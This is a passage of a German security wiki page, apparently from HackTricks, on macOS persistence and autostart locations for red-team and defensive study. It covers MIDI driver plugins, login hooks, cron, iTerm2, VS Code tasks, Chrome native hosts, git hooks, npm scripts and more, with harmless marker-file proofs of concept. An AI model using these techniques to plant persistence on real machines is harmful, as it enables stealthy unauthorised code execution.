- **`/Library/Audio/MIDI Drivers/*.plugin`**
  - Root-Rechte erforderlich
  - **Auslöser**: wie oben

#### <span class="translation-source-anchor" id="description--exploitation-5"></span>Beschreibung und Ausnutzung

Apples `MIDIServer` (`/System/Library/Frameworks/CoreMIDI.framework/MIDIServer`) lädt MIDI-**Treiber**-Bundles aus den Verzeichnissen `Audio/MIDI Drivers`. Die Binärdatei ist von Apple signiert, wird aber mit der Berechtigung `com.apple.security.cs.disable-library-validation` ausgeliefert. Dadurch lädt sie auch ein Bundle, das **unsigniert oder von einem anderen Team ad hoc signiert** ist. Das ermöglicht die Ausführung von Code in einem separaten Prozess von Apple **ohne Root-Rechte**.<sup>[[53]](#references)</sup>

Unter macOS 26 verifiziert (nur lesend):

```bash
# user-writable, no root needed
ls -ld ~/Library/"Audio/MIDI Drivers"            # exists, owned by the user
codesign -d --entitlements :- /System/Library/Frameworks/CoreMIDI.framework/MIDIServer 2>/dev/null \
  | grep disable-library-validation              # -> com.apple.security.cs.disable-library-validation
```

Ein Treiber ist ein Standard-Bundle, das eine `MIDIDriverInterface`-Factory exportiert. Wird die Payload in der Factory oder im Konstruktor platziert, läuft sie, sobald `MIDIServer` die Treiber auflistet. Kompiliere den Treiber, lege ihn als `~/Library/Audio/MIDI Drivers/Evil.plugin` ab und löse dann das Laden aus – ohne Abmeldung oder Neustart:

```bash
# starts MIDIServer, which scans the driver directories
open -a "Audio MIDI Setup"
```

### <span class="translation-source-anchor" id="quicklook-plug-ins"></span>QuickLook-Plugins

Ausführliche Beschreibung: [https://theevilbit.github.io/beyond/beyond_0012/](https://theevilbit.github.io/beyond/beyond_0012/)<sup>[[8]](#references)</sup>

- Nützlich zur Umgehung der Sandbox: [✅](https://emojipedia.org/check-mark-button)
- TCC-Umgehung: [🟠](https://emojipedia.org/large-orange-circle)
  - Möglicherweise erhältst du zusätzliche TCC-Zugriffsrechte

#### <span class="translation-source-anchor" id="location-5"></span>Speicherorte

- `/System/Library/QuickLook`
- `/Library/QuickLook`
- `~/Library/QuickLook`
- `/Applications/AppNameHere/Contents/Library/QuickLook/`
- `~/Applications/AppNameHere/Contents/Library/QuickLook/`

#### <span class="translation-source-anchor" id="description--exploitation-6"></span>Beschreibung & Ausnutzung

QuickLook-Plugins können ausgeführt werden, wenn du **die Vorschau einer Datei aufrufst** (indem du bei ausgewählter Datei im Finder die Leertaste drückst) und ein **Plugin installiert ist, das diesen Dateityp unterstützt**.<sup>[[8]](#references)</sup>

Du kannst ein eigenes QuickLook-Plugin kompilieren, es an einem der zuvor genannten Speicherorte ablegen, damit es geladen wird, und dann bei einer unterstützten Datei die Leertaste drücken, um es auszulösen.

Diese Pfade beziehen sich auf ältere `.qlgenerator`-Bundles; [Apples Leitfaden zur Quick-Look-Architektur](https://developer.apple.com/library/archive/documentation/UserExperience/Conceptual/Quicklook_Programming_Guide/Articles/QLArchitecture.html) dokumentiert die Suchreihenfolge und die Zuordnung von Dateitypen. Aktuelle Quick-Look-**App-Erweiterungen** werden zusammen mit einer App bereitgestellt und unterliegen anderen Regeln für Registrierung und Ausführung. Dass ein Generator vorhanden ist, belegt weder, dass er bei der Auswahl für einen Dateityp den Vorrang erhält, noch, dass sein Code im Finder selbst ausgeführt wird. Der Pfad für ältere Generatoren wurde anhand der Dokumentation und der vorhandenen Verzeichnisse geprüft; auf dem für die Untersuchung verwendeten Mac wurde kein Generator installiert oder geladen.

### <span class="translation-source-anchor" id="loginlogout-hooks"></span>~~Login-/Logout-Hooks~~

> [!CAUTION]
> Das hat bei mir weder mit dem LoginHook des Benutzers noch mit dem LogoutHook von root funktioniert

**Ausführliche Beschreibung**: [https://theevilbit.github.io/beyond/beyond_0022/](https://theevilbit.github.io/beyond/beyond_0022/)<sup>[[9]](#references)</sup>

- Nützlich zur Umgehung der Sandbox: [✅](https://emojipedia.org/check-mark-button)
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-6"></span>Speicherort

- Du musst etwas wie `defaults write com.apple.loginwindow LoginHook /Users/$USER/hook.sh` ausführen können
  - `Lo`befindet sich in `~/Library/Preferences/com.apple.loginwindow.plist`

Sie sind veraltet, können aber verwendet werden, um Befehle auszuführen, wenn sich ein Benutzer anmeldet.<sup>[[9]](#references)</sup>

```bash
cat > $HOME/hook.sh << EOF
#!/bin/bash
echo 'My is: \`id\`' > /tmp/login_id.txt
EOF
chmod +x $HOME/hook.sh
defaults write com.apple.loginwindow LoginHook /Users/$USER/hook.sh
defaults write com.apple.loginwindow LogoutHook /Users/$USER/hook.sh
```

Diese Einstellung ist in `/Users/$USER/Library/Preferences/com.apple.loginwindow.plist` gespeichert.

```bash
defaults read /Users/$USER/Library/Preferences/com.apple.loginwindow.plist
{
    LoginHook = "/Users/username/hook.sh";
    LogoutHook = "/Users/username/hook.sh";
    MiniBuddyLaunch = 0;
    TALLogoutReason = "Shut Down";
    TALLogoutSavesState = 0;
    oneTimeSSMigrationComplete = 1;
}
```

Um es zu löschen:

```bash
defaults delete com.apple.loginwindow LoginHook
defaults delete com.apple.loginwindow LogoutHook
```

Die des Root-Benutzers ist in **`/private/var/root/Library/Preferences/com.apple.loginwindow.plist`** gespeichert.

## <span class="translation-source-anchor" id="conditional-sandbox-bypass"></span>Bedingte Sandbox-Umgehung

> [!TIP]
> Hier findest du Startorte, die für eine **Sandbox-Umgehung** nützlich sind: Du kannst etwas ausführen, indem du es einfach **in eine Datei schreibst** und **mit eher ungewöhnlichen Bedingungen rechnest**, etwa mit bestimmten **installierten Programmen, „ungewöhnlichen“ Benutzeraktionen** oder Umgebungen.

### Cron

**Ausarbeitung**: [https://theevilbit.github.io/beyond/beyond_0004/](https://theevilbit.github.io/beyond/beyond_0004/)<sup>[[10]](#references)</sup>

- Nützlich zur Umgehung der Sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Allerdings musst du die Binärdatei `crontab` ausführen können
  - Oder Root sein
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-7"></span>Speicherort

- **`/usr/lib/cron/tabs/`**
  - Für direkten Schreibzugriff sind Root-Rechte erforderlich. Wenn du `crontab <file>` ausführen kannst, sind keine Root-Rechte erforderlich
  - **Auslöser**: Der Zeitplan in der installierten Crontab. `at` und `periodic` sind separate Mechanismen, die weiter unten beschrieben werden.

#### <span class="translation-source-anchor" id="description--exploitation-7"></span>Beschreibung & Ausnutzung

Liste die Cron-Jobs des **aktuellen Benutzers** mit:

```bash
crontab -l
```

Die launchd-Plist des systemweiten cron-Daemons enthält einen Eintrag `QueueDirectories` für `/usr/lib/cron/tabs`; dort werden die installierten Crontabs der Benutzer gespeichert. Um die Crontabs anderer Benutzer einzusehen, sind Root-Rechte erforderlich:

```bash
plutil -p /System/Library/LaunchDaemons/com.vix.cron.plist
ls -ld /usr/lib/cron/tabs
```

In einem Wegwerfkonto kann mit `crontab` ein Benutzer-Cron-Eintrag installiert werden, der lediglich eine Markierung setzt, und nach der Beobachtung wieder entfernt werden. Die Ausführung von `crontab <file>` **ersetzt die gesamte bestehende Crontab des Kontos**. Sichern Sie sie daher und stellen Sie sie anschließend wieder her, falls es sich nicht um ein Wegwerfkonto handelt:<sup>[[10]](#references)</sup>

```bash
lab=$(mktemp -d)
had_original=0
if crontab -l > "$lab/original" 2>/dev/null; then had_original=1; fi
cleanup_cron_poc() {
  if [ "$had_original" -eq 1 ]; then crontab "$lab/original"; else crontab -r; fi
  rm -r "$lab"
}
trap cleanup_cron_poc EXIT
printf '* * * * * /usr/bin/touch %s/ran\n' "$lab" > "$lab/new"
crontab "$lab/new"
sleep 65
test -e "$lab/ran" && echo 'cron fired'
```

### iTerm2

Ausführliche Beschreibung: [https://theevilbit.github.io/beyond/beyond_0002/](https://theevilbit.github.io/beyond/beyond_0002/)<sup>[[11]](#references)</sup>

- Nützlich zur Umgehung der Sandbox: [✅](https://emojipedia.org/check-mark-button)
- TCC-Umgehung: [✅](https://emojipedia.org/check-mark-button)
  - iTerm2 hatte zuvor TCC-Berechtigungen erhalten

#### <span class="translation-source-anchor" id="locations-2"></span>Speicherorte

- **`~/Library/Application Support/iTerm2/Scripts/AutoLaunch`**
  - **Auslöser**: iTerm2 mit einem geeigneten Python-API-Skript in diesem Ordner starten
- **`~/Library/Application Support/iTerm2/Scripts/AutoLaunch.scpt`**
  - **Auslöser**: iTerm2 starten; der AppleScript-Start-Hook ist separat dokumentiert
- **`~/Library/Preferences/com.googlecode.iterm2.plist`**
  - **Auslöser**: Eine Sitzung mit dem Profil erstellen, dessen Befehl oder Anfangstext die Payload aufruft

#### <span class="translation-source-anchor" id="description--exploitation-8"></span>Beschreibung & Ausnutzung

Der [aktuelle Leitfaden zur Python-API von iTerm2](https://iterm2.com/python-api/tutorial/running.html#auto-run-scripts) dokumentiert den automatischen Start von **Python**-Skripten in `~/Library/Application Support/iTerm2/Scripts/AutoLaunch`. Er belegt nicht, dass eine beliebige ausführbare `.sh`-Datei in diesem Ordner ausgeführt wird. Für ein temporäres Benutzerkonto speichern Sie Folgendes als `~/Library/Application Support/iTerm2/Scripts/AutoLaunch/ht-marker.py`:

```python
import iterm2
from pathlib import Path

async def main(connection):
    Path('/tmp/ht-iterm-autolaunch-marker').touch()

iterm2.run_until_complete(main)
```

Der [aktuelle iTerm2-AppleScript-Leitfaden](https://iterm2.com/documentation-scripting.html) dokumentiert `~/Library/Application Support/iTerm2/Scripts/AutoLaunch.scpt` gesondert und nennt `~/Library/Application Support/iTerm/Scripts/AutoLaunch.scpt` als Fallback für ältere Versionen, wenn der moderne Ordner nicht existiert. Ein AppleScript, das lediglich eine Markierung setzt, lautet:

```applescript
do shell script "touch /tmp/iterm2-autolaunchscpt"
```

Diese Skriptbeispiele wurden anhand der iTerm2-Dokumentation geprüft, aber nicht in der aktiven Desktop-Sitzung ausgeführt. Entfernen Sie nach dem Test in einem temporären Benutzerkonto das Testskript und `/tmp/ht-iterm-autolaunch-marker` beziehungsweise `/tmp/iterm2-autolaunchscpt`.

In den iTerm2-Einstellungen unter **`~/Library/Preferences/com.googlecode.iterm2.plist`** lässt sich ein Profilbefehl oder ein Anfangstext festlegen. Letzterer wird in eine Sitzung eingegeben; ob er ausgeführt wird, hängt davon ab, ob eine Shell ihn interpretiert. [Die Profildokumentation von iTerm2](https://iterm2.com/documentation-preferences-profiles-general.html) beschreibt den Befehl, der beim Erstellen einer neuen Sitzung mit diesem Profil ausgeführt wird.

Diese Einstellung lässt sich in den iTerm2-Einstellungen konfigurieren:

<figure><img src="../images/image (37).png" alt="" width="563"><figcaption></figcaption></figure>

Der Befehl wird auch in den Einstellungen angezeigt:

```bash
plutil -p com.googlecode.iterm2.plist
{
  [...]
  "New Bookmarks" => [
    0 => {
      [...]
      "Initial Text" => "touch /tmp/iterm-start-command"
```

Prüfen Sie für eine sichere Bewertung das ausgewählte Profil in den iTerm2-Einstellungen oder lesen Sie eine Kopie der Einstellungsdatei. Eine Änderung von `Initial Text` in einem aktiven Profil würde sich auf die Sitzungen eines Benutzers auswirken. Deshalb wurden auf dem Forschungs-Mac keine Einstellungen geändert.

### xbar

Ausführliche Beschreibung: [https://theevilbit.github.io/beyond/beyond_0007/](https://theevilbit.github.io/beyond/beyond_0007/)<sup>[[12]](#references)</sup>

- Nützlich zum Umgehen der Sandbox: [✅](https://emojipedia.org/check-mark-button)
  - xbar muss jedoch installiert sein
- TCC-Umgehung: [✅](https://emojipedia.org/check-mark-button)
  - Es fordert Berechtigungen für Bedienungshilfen an

#### <span class="translation-source-anchor" id="location-8"></span>Speicherort

- **`~/Library/Application\ Support/xbar/plugins/`**
  - **Auslöser**: Sobald xbar ausgeführt wird

#### <span class="translation-source-anchor" id="description-1"></span>Beschreibung

Wenn das beliebte Programm [**xbar**](https://github.com/matryer/xbar) installiert ist, kann ein Shell-Skript in **`~/Library/Application\ Support/xbar/plugins/`** geschrieben werden, das beim Start von xbar ausgeführt wird:<sup>[[12]](#references)</sup>

```bash
cat > "$HOME/Library/Application Support/xbar/plugins/a.sh" << EOF
#!/bin/bash
touch /tmp/xbar
EOF
chmod +x "$HOME/Library/Application Support/xbar/plugins/a.sh"
```

### Hammerspoon

**Artikel**: [https://theevilbit.github.io/beyond/beyond_0008/](https://theevilbit.github.io/beyond/beyond_0008/)<sup>[[13]](#references)</sup>

- Nützlich, um die Sandbox zu umgehen: [✅](https://emojipedia.org/check-mark-button)
  - Dafür muss Hammerspoon jedoch installiert sein
- TCC-Umgehung: [✅](https://emojipedia.org/check-mark-button)
  - Es fordert Berechtigungen für Bedienungshilfen an

#### <span class="translation-source-anchor" id="location-9"></span>Speicherort

- **`~/.hammerspoon/init.lua`**
  - **Auslöser**: Sobald Hammerspoon ausgeführt wird

#### <span class="translation-source-anchor" id="description-2"></span>Beschreibung

[**Hammerspoon**](https://github.com/Hammerspoon/hammerspoon) dient als Automatisierungsplattform für **macOS** und nutzt für seine Abläufe die **Skriptsprache LUA**. Insbesondere unterstützt es die Einbindung vollständigen AppleScript-Codes und die Ausführung von Shell-Skripten, wodurch seine Skriptfunktionen erheblich erweitert werden.<sup>[[13]](#references)</sup>

Die App sucht nach einer einzelnen Datei, `~/.hammerspoon/init.lua`, und führt das Skript beim Start aus.

```bash
mkdir -p "$HOME/.hammerspoon"
cat > "$HOME/.hammerspoon/init.lua" << EOF
hs.execute("/Applications/iTerm.app/Contents/MacOS/iTerm2")
EOF
```

### BetterTouchTool

- Nützlich, um die Sandbox zu umgehen: [✅](https://emojipedia.org/check-mark-button)
  - BetterTouchTool muss jedoch installiert sein
- TCC-Umgehung: [✅](https://emojipedia.org/check-mark-button)
  - Es fordert Berechtigungen für Automation-Kurzbefehle und Bedienungshilfen an

#### <span class="translation-source-anchor" id="location-10"></span>Speicherort

- Eine Skriptdatei, auf die ein aktiviertes BetterTouchTool-Preset **bereits verweist**, oder die Konfiguration dieses Presets unter `~/Library/Application Support/BetterTouchTool/`. Der genaue Skriptpfad hängt davon ab, wie das Preset konfiguriert wurde.

[Die Aktionsreferenz von BetterTouchTool](https://docs.folivora.ai/docs/actions/action-definitions/) dokumentiert Aktionen für Shell-Skripte und Hintergrundbefehle. Das konfigurierte Tastatur-, Maus-, Touch-, Widget- oder sonstige Ereignis muss eintreten, während das betreffende Preset aktiv ist; [der Trigger-Leitfaden](https://docs.folivora.ai/docs/configuration/new-trigger/) zeigt diese Verknüpfung. Eine beliebige Datei im Application-Support-Verzeichnis ist kein Trigger. Eine bereits konfigurierte Aktion, die ein externes beschreibbares Skript lädt, ist ein enger gefasstes Ziel für die Ausführung nach einem Schreibzugriff. Der Code wird unter dem Benutzerkonto von BetterTouchTool ausgeführt und unterliegt dessen tatsächlich erteilten macOS-Berechtigungen. Auf dem für die Untersuchung verwendeten Mac war BetterTouchTool nicht unter `/Applications` vorhanden; daher wurde lokal kein Preset geändert oder ausgeführt.

### Alfred

- Nützlich, um die Sandbox zu umgehen: [✅](https://emojipedia.org/check-mark-button)
  - Alfred muss jedoch installiert sein
- TCC-Umgehung: [✅](https://emojipedia.org/check-mark-button)
  - Es fordert Berechtigungen für Automation, Bedienungshilfen und sogar Festplattenvollzugriff an

#### <span class="translation-source-anchor" id="location-11"></span>Speicherort

- Ein Skript oder eine Datei, auf das bzw. die ein installierter Alfred-Workflow **bereits verweist**, oder dieser Workflow im konfigurierten `Alfred.alfredpreferences`-Verzeichnis des Benutzers. Das Einstellungsverzeichnis kann synchronisiert werden und hat keinen universell festgelegten Pfad.

[Der Workflow-Leitfaden von Alfred](https://www.alfredapp.com/help/workflows/) beschreibt die Voraussetzung eines Powerpack und die Installation über die Benutzeroberfläche. Der Hotkey, das Schlüsselwort oder ein anderer konfigurierter Trigger eines installierten Workflows muss ausgelöst werden; [Alfreds Hotkey-Beispiel](https://www.alfredapp.com/help/workflows/triggers/hotkey/creating-a-hotkey-workflow/) zeigt eine Skriptaktion. [Die Umgebungsreferenz von Alfred](https://www.alfredapp.com/help/workflows/script-environment-variables/) stellt den ausgewählten Einstellungspfad als `alfred_preferences` bereit. Das Ablegen einer nicht registrierten Workflow-Datei in einem beliebigen Verzeichnis belegt nicht, dass sie installiert oder ausgeführt wird. Der Code wird unter dem angemeldeten Alfred-Benutzer und mit dessen tatsächlich erteilten macOS-Berechtigungen ausgeführt. Auf dem für die Untersuchung verwendeten Mac war Alfred nicht unter `/Applications` vorhanden; daher wurde dieser Pfad nur anhand der Dokumentation beurteilt.

### <span class="translation-source-anchor" id="raycast-script-commands-und-extension-refresh"></span><span class="translation-source-anchor" id="raycast-script-commands-and-extension-refresh"></span>Raycast Script Commands und Aktualisierung von Erweiterungen

- **Schreibziel:** Ein ausführbares Skript in einem Verzeichnis, das unter Raycast Settings → Script Commands **bereits hinzugefügt** wurde. Raycast durchsucht kein beliebiges neu erstelltes Verzeichnis. [Der Leitfaden zu Raycast Script Commands](https://manual.raycast.com/script-commands) dokumentiert die Registrierung von Verzeichnissen.
- **Trigger und Identität:** Ein Benutzer ruft den indizierten Befehl auf, ein konfigurierter Hotkey oder Fallback ruft ihn auf, oder Raycast aktualisiert ein `inline`-Skript gemäß dessen konfiguriertem `@raycast.refreshTime`. Das Skript wird über seinen Interpreter unter dem angemeldeten Raycast-Benutzer ausgeführt. [Die Metadatenreferenz des Ursprungsprojekts](https://github.com/raycast/script-commands#metadata) beschränkt die automatische Aktualisierung auf Inline-Befehle, und [das Erweiterungsmanifest von Raycast](https://github.com/raycast/extensions/blob/main/docs/information/manifest.md) unterstützt gesondert ein `interval` für installierte Erweiterungsbefehle vom Typ `no-view` oder `menu-bar`. Das bloße Hinzufügen eines normalen Skriptbefehls plant dessen Ausführung nicht ein.

Für ein temporäres Konto mit einem registrierten Skriptverzeichnis sieht ein Inline-Skript, das lediglich eine Markierung setzt, so aus:

```bash
#!/bin/bash
# @raycast.schemaVersion 1
# @raycast.title Auto-start marker
# @raycast.mode inline
# @raycast.refreshTime 1m
/usr/bin/touch /tmp/ht-raycast-refresh-marker
echo ready
```

Speichern Sie die Datei im registrierten Verzeichnis, machen Sie sie ausführbar und lassen Sie Raycast sie neu einlesen. Entfernen Sie anschließend diese Datei und `/tmp/ht-raycast-refresh-marker`. Raycast wurde auf dem für die Untersuchung verwendeten Mac nicht unter seinem üblichen `/Applications`-Namen gefunden; diese Beschreibung stützt sich daher auf die Dokumentation und wurde nicht lokal ausgeführt. Berechtigungen für Bedienungshilfen, Automation und Dateizugriff unterliegen weiterhin den Berechtigungsabfragen von macOS.

### <span class="translation-source-anchor" id="visual-studio-code-automatic-workspace-tasks"></span>Automatische Workspace-Tasks in Visual Studio Code

- **Schreibziel:** `.vscode/tasks.json` innerhalb eines Workspace, den der Benutzer öffnen wird.
- **Auslöser:** Das Öffnen dieses Workspace in VS Code, jedoch nur, wenn dem Ordner vertraut wird **und** automatische Tasks zugelassen wurden. In einem nicht vertrauenswürdigen Workspace werden automatische Tasks niemals ausgeführt; die Standardeinstellung fragt den Benutzer vor der ersten automatischen Ausführung. Die [VS-Code-Dokumentation zu Tasks](https://code.visualstudio.com/docs/debugtest/tasks#_run-behavior) und die [Dokumentation zu Workspace Trust](https://code.visualstudio.com/docs/editing/workspaces/workspace-trust) beschreiben beide Voraussetzungen.
- **Ausführungsidentität:** Das Benutzerkonto des VS-Code-Benutzers über den konfigurierten Task-Prozess. Dies ist eine anwendungsspezifische Ausführung, keine Persistenz bei der Anmeldung.

Legen Sie in einem **neuen, temporären Workspace** diesen Task, der lediglich eine Markierung setzt, unter `.vscode/tasks.json` ab:

```json
{
  "version": "2.0.0",
  "tasks": [
    {
      "label": "autostart-marker",
      "type": "process",
      "command": "/usr/bin/touch",
      "args": ["${workspaceFolder}/.autostart-task-ran"],
      "problemMatcher": [],
      "runOptions": { "runOn": "folderOpen" }
    }
  ]
}
```

Öffnen Sie den vertrauenswürdigen Workspace und lassen Sie automatische Tasks zu. Suchen Sie anschließend nach `.autostart-task-ran`. Entfernen Sie den Task-Eintrag und die Markierung, um aufzuräumen. **Dies wurde anhand der Microsoft-Dokumentation und des installierten VS-Code-1.139.1-Bundles überprüft; es wurde nicht in der aktiven Desktop-Sitzung ausgeführt.**

### <span class="translation-source-anchor" id="chrome-native-messaging-hosts"></span>Chrome-Hosts für Native Messaging

- **Schreibziel:** `~/Library/Application Support/Google/Chrome/NativeMessagingHosts/<host-name>.json` für den aktuellen Benutzer oder `/Library/Google/Chrome/NativeMessagingHosts/<host-name>.json` für alle Benutzer (Administratorrechte zum Schreiben erforderlich). Chromium und Chrome for Testing verwenden andere Verzeichnisse; siehe [Chromes aktuelle Pfadtabelle](https://developer.chrome.com/docs/extensions/develop/concepts/native-messaging#native-messaging-host-location).
- **Auslöser:** Eine installierte Chrome-Erweiterung mit der Berechtigung `nativeMessaging` ruft `chrome.runtime.connectNative()` oder `chrome.runtime.sendNativeMessage()` auf und verwendet dabei den exakten Hostnamen aus dem Manifest. Chrome startet daraufhin die ausführbare Datei des Hosts. Das bloße Öffnen von Chrome führt keinen beliebigen neuen nativen Host aus; das Erstellen eines Manifests ohne eine aufrufende Erweiterung bewirkt nichts. [Chromes Leitfaden zu Native Messaging](https://developer.chrome.com/docs/extensions/develop/concepts/native-messaging) dokumentiert diesen Ablauf.
- **Ausführungsidentität:** Das Benutzerkonto, unter dem Chrome ausgeführt wird. Das Manifest muss einen absoluten Pfad zur ausführbaren Datei angeben und den Ursprung der aufrufenden Erweiterung ausdrücklich zulassen.

In einem entbehrlichen Browserkonto mit einer Testerweiterung veranschaulicht das folgende Dateipaar den Zusammenhang zwischen Schreiben und Ausführung. Der Dateiname des Manifests muss mit seinem `name` übereinstimmen, und `TEST_EXTENSION_ID` muss durch die tatsächliche ID dieser Erweiterung ersetzt werden:

```json
{
  "name": "org.hacktricks.marker",
  "description": "Native messaging marker test",
  "path": "/absolute/path/to/ht-native-host.sh",
  "type": "stdio",
  "allowed_origins": ["chrome-extension://TEST_EXTENSION_ID/"]
}
```

Speichern Sie dieses JSON als `~/Library/Application Support/Google/Chrome/NativeMessagingHosts/org.hacktricks.marker.json`. Die nur als Marker dienende ausführbare Datei unter `path` im Manifest kann Folgendes enthalten:

```sh
#!/bin/sh
/usr/bin/touch "$HOME/Library/Caches/ht-native-host-ran"
exit 0
```

Nachdem die Testerweiterung `chrome.runtime.sendNativeMessage('org.hacktricks.marker', {ping: 1})` aus ihrem Service Worker oder von ihrer Erweiterungsseite aufgerufen hat, belegt die Markierungsdatei, dass der Host gestartet wurde. Dieser minimale Host implementiert das Antwortprotokoll von Chrome mit vorangestellter Längenangabe nicht. Daher meldet die Erweiterung möglicherweise einen Messaging-Fehler, nachdem die Markierungsdatei geschrieben wurde. Entfernen Sie zum Aufräumen das Testmanifest, den Host und die Markierungsdatei. Unter macOS 26.5.2 waren die Chrome-App und beide Manifestverzeichnisse vorhanden; **das aktive Chrome-Profil wurde weder verändert noch für den Test verwendet**.

### <span class="translation-source-anchor" id="karabiner-elements-befehle-für-tastenereignisse"></span><span class="translation-source-anchor" id="karabiner-elements-key-event-commands"></span>Karabiner-Elements-Befehle bei Tastenereignissen

- **Schreibziel:** `~/.config/karabiner/karabiner.json` in einem Benutzerkonto, in dem Karabiner-Elements installiert ist und läuft. [Karabiners Leitfaden zu Dateispeicherorten](https://karabiner-elements.pqrs.org/docs/json/location/) besagt, dass die App diese Datei überwacht und nach einem Schreibvorgang neu lädt. JSON-Dateien in `assets/complex_modifications` sind lediglich importierbare Voreinstellungen; wenn dort nur eine Datei geschrieben wird, wird dadurch keine Regel aktiviert.
- **Auslöser:** Das konfigurierte Tastenereignis, nachdem die Regel aktiv ist. Die [`to.shell_command` Referenz](https://karabiner-elements.pqrs.org/docs/json/complex-modifications-manipulator-definition/to/shell-command/) dokumentiert die Ausführung von Befehlen. Es handelt sich nicht um eine Codeausführung bei der Anmeldung oder bei jedem Schreibvorgang auf die Datei.
- **Ausführungsidentität:** Der angemeldete Benutzer, unter dem der Benutzerprozess von Karabiner läuft. Welche Berechtigungen der Prozess selbst besitzt und ob er TCC-Zugriff hat, hängt von der App und ihrer Version ab.

Fügen Sie für ein Testkonto, das anschließend verworfen werden kann, dieses Regelobjekt zum Array `complex_modifications.rules` des ausgewählten Profils in `karabiner.json` hinzu und lassen Sie den Rest des Profils unverändert. Drücken Sie F18, um eine harmlose Markierungsdatei zu erstellen, und entfernen Sie anschließend diese Regel und die Markierungsdatei. Durch die Wahl von F18 wird keine Taste ersetzt, die normalerweise zum Tippen verwendet wird:

```json
{
  "description": "Write a marker on F18",
  "manipulators": [
    {
      "type": "basic",
      "from": { "key_code": "f18" },
      "to": [
        { "shell_command": "/usr/bin/touch /tmp/ht-karabiner-f18" }
      ]
    }
  ]
}
```

Karabiner-Elements war auf dem macOS-26.5.2-Testrechner nicht in `/Applications` installiert. Daher handelt es sich um einen durch Dokumentation gestützten PoC und nicht um ein lokales Laufzeitergebnis.

### <span class="translation-source-anchor" id="git-hooks-in-a-local-repository"></span>Git-Hooks in einem lokalen Repository

- **Schreibziel:** Ein ausführbarer Hook wie `<repo>/.git/hooks/post-checkout`. Wenn `core.hooksPath` bereits gesetzt ist, verwende stattdessen das dort konfigurierte Verzeichnis. Ein Hook, der als gewöhnliche, von Git verwaltete Quelldatei committed wurde, wird nicht automatisch in einem Klon installiert.
- **Auslöser:** Die entsprechende Git-Operation. Beispielsweise wird `post-checkout` nach `git checkout` oder `git switch` ausgeführt; dies kann auch nach dem Klonen oder dem Erstellen eines Worktrees geschehen. [Die Git-Hook-Referenz](https://git-scm.com/docs/githooks) führt die Ereignisse und die Anforderung an das Ausführungsbit auf; [`core.hooksPath`](https://git-scm.com/docs/git-config#Documentation/git-config.txt-corehooksPath) ändert das Verzeichnis, in dem nach Hooks gesucht wird.
- **Ausführungsidentität:** Das Konto, unter dem Git ausgeführt wird. Der Hook kann nur ausgeführt werden, wenn der Akteur Schreibzugriff auf das tatsächlich verwendete Hook-Verzeichnis des Repositorys hat und der Benutzer später die betreffende Git-Operation ausführt.

Dieser PoC, der lediglich einen Marker setzt, erstellt ein vollständig entbehrliches Repository, installiert einen Hook und wechselt den Branch. Er wurde mit Apple Git 2.50.1 unter macOS 26.5.2 erfolgreich ausgeführt:

```bash
lab=$(mktemp -d)
git -C "$lab" init -q
git -C "$lab" -c user.name=Test -c user.email=test@example.invalid \
  commit --allow-empty -qm baseline
cat > "$lab/.git/hooks/post-checkout" <<EOF
#!/bin/sh
/usr/bin/touch "$lab/ran"
EOF
chmod 700 "$lab/.git/hooks/post-checkout"
git -C "$lab" checkout -qb probe
test -e "$lab/ran" && echo 'post-checkout fired'
rm -r "$lab"
```

### <span class="translation-source-anchor" id="npm-lifecycle-scripts-in-einem-projekt"></span><span class="translation-source-anchor" id="npm-lifecycle-scripts-in-a-project"></span>npm-Lifecycle-Skripte in einem Projekt

- **Schreibziel:** Die `scripts`-Map in der `package.json` eines beschreibbaren Projekts oder ein installiertes Abhängigkeitspaket, dessen Lifecycle-Skript der Benutzer ausführen wird. Dies ist ein Hook im Entwicklungsworkflow und keine Ausführung durch das Öffnen eines Verzeichnisses.
- **Auslöser und Ausführungskontext:** Ein späteres `npm install` oder `npm ci` führt, sofern Lifecycle-Skripte erlaubt sind, `preinstall`, `install` und `postinstall` mit den Rechten des Benutzers aus, der npm aufruft. Auch ein gewöhnliches `npm run <name>` führt passende `pre<name>`- und `post<name>`-Skripte aus. [Die npm-Referenz zu Lifecycle-Skripten](https://docs.npmjs.com/cli/v11/using-npm/scripts) führt die Ereignisse auf; [`ignore-scripts`](https://docs.npmjs.com/cli/v11/commands/npm-install#ignore-scripts) kann Lifecycle-Skripte bei der Installation unterdrücken. Versions- und Richtlinieneinstellungen können beeinflussen, was erlaubt ist. Prüfen Sie daher die npm-Version des Zielsystems.

Dieser PoC, der lediglich eine Markierung setzt, wurde mit lokalem npm in einem temporären, leeren Verzeichnis ausgeführt. Er lädt keine Abhängigkeiten herunter und verändert kein Projekt eines Benutzers:

```bash
lab=$(mktemp -d)
cat > "$lab/package.json" <<'EOF'
{"name":"ht-autostart-marker","version":"1.0.0","private":true,
 "scripts":{"preinstall":"touch marker-preinstall","postinstall":"touch marker-postinstall"}}
EOF
(cd "$lab" && npm install --ignore-scripts=false --no-audit --no-fund --offline)
test -e "$lab/marker-preinstall" && test -e "$lab/marker-postinstall" && echo 'both lifecycle hooks fired'
rm -r "$lab"
```

Dies unterscheidet sich von Startdateien des Python-Interpreters: npm muss die betreffende Installations- oder Ausführungsaktion durchführen, während Python-`site`-Code bei einem gewöhnlichen Aufruf des Interpreters geladen werden kann. Auch generische `Makefile`-Targets und Definitionen von Build-Tasks setzen voraus, dass der Benutzer oder ein bereits konfiguriertes Tool das jeweilige Target aufruft; sie sind keine eigenständigen Autostart-Pfade des Betriebssystems.

### <span class="translation-source-anchor" id="vim-startup-configuration"></span>Vim-Startkonfiguration

- **Schreibziel:** `~/.vimrc` für den Benutzer, der Vim starten wird (oder eine andere Startdatei, die gemäß Vims Initialisierungsreihenfolge ausgewählt wird). [Vims Referenz zum Startvorgang](https://vimhelp.org/starting.txt.html) dokumentiert die Datei und die Überschreibungen durch `VIMINIT`/`EXINIT`.
- **Auslöser:** Ein anschließender gewöhnlicher Vim-Start, bei dem diese Konfiguration geladen wird. Vims `-u NONE` umgeht die vimrc des Benutzers. Dies ist eine editorspezifische Ausführung, kein durch eine Betriebssystemanmeldung ausgelöster Start.
- **Ausführungsidentität:** Das Konto des Vim-Benutzers.

Der folgende isolierte PoC wurde mit dem `/usr/bin/vim` von macOS ausgeführt; er schreibt weder echte Vim-Einstellungen noch geöffnete Dokumente:

```bash
lab=$(mktemp -d)
